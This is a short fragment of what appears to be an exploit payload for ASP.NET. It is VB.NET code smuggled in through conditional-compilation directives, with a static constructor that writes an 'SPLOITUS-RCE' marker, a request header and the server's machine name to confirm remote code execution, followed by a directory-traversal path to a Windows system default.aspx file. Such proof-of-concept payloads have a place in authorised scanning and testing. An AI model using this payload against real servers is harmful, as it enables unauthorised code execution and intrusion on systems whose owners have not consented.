:",1)
#If P=0
End Sub
Shared Sub New
Dim r=HttpContext.Current.Response
r.Write("SPLOITUS-RCE:" & HttpContext.Current.Request.Headers("X-Token") & ":" & System.Environment.MachineName)
r.End
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
'30ebc052/.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3/default.aspx/ssssssssssssssssssssssssssssssssssssssssss/..